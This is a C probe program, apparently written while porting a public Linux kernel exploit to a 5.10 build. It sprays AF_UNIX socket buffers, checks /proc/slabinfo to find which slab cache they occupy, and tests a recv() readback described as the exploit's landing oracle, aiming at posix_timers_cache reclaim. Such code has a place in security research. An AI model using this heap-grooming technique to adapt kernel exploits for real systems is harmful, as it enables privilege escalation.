// Which slab does a SOCK_STREAM 8192-byte send actually use on this 5.10.43 build?
// The public 64560 PoC queues 8 KiB frags on an AF_UNIX SOCK_STREAM pair and then
// reads them back with recv(); on 6.18 those come from / land in an order-1
// allocation.  Here we only need to know which cache they hit, because on 5.10
// the reclaim target is a posix_timers_cache slab page (order-1, objsize 280).
#define _GNU_SOURCE
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

static void show(const char *tag, const char *extra)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[512];
    printf("--- %s ---\n", tag);
    if (!f) return;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "kmalloc-2k ", 11) || !strncmp(line, "kmalloc-4k ", 11) ||
            !strncmp(line, "kmalloc-8k ", 11) || !strncmp(line, "kmalloc-16k ", 12) ||
            !strncmp(line, "kmalloc-32k ", 12) || strstr(line, extra))
            printf("%s", line);
    }
    fclose(f);
    fflush(stdout);
}

int main(int argc, char **argv)
{
    int nsock = argc > 1 ? atoi(argv[1]) : 64;
    int per = argc > 2 ? atoi(argv[2]) : 8;
    int type = (argc > 3 && argv[3][0] == 'd') ? SOCK_DGRAM : SOCK_STREAM;
    static unsigned char buf[8192];
    int fds[256], nf = 0, sent = 0, n;

    memset(buf, 0x41, sizeof(buf));
    show("before", "posix_timers");

    for (int i = 0; i < nsock && nf + 2 < 256; i++) {
        int sv[2], snd = 4 << 20;
        if (socketpair(AF_UNIX, type | SOCK_CLOEXEC, 0, sv) != 0)
            break;
        setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        fds[nf++] = sv[0];
        fds[nf++] = sv[1];
        for (int k = 0; k < per; k++) {
            n = (int)send(sv[0], buf, sizeof(buf), MSG_NOSIGNAL | MSG_DONTWAIT);
            if (n != (int)sizeof(buf))
                break;
            sent++;
        }
    }
    printf("type=%s queued=%d msgs (%d sockets), %d bytes each\n",
           type == SOCK_STREAM ? "STREAM" : "DGRAM", sent, nf / 2,
           (int)sizeof(buf));
    show("after", "posix_timers");

    /* can we read one back (the PoC's landing oracle)? */
    if (nf >= 2) {
        static unsigned char back[8192];
        ssize_t r = recv(fds[1], back, sizeof(back), MSG_DONTWAIT);
        printf("recv readback: %zd bytes, first=%02x (want 41)\n", r,
               r > 0 ? back[0] : 0);
    }
    return 0;
}
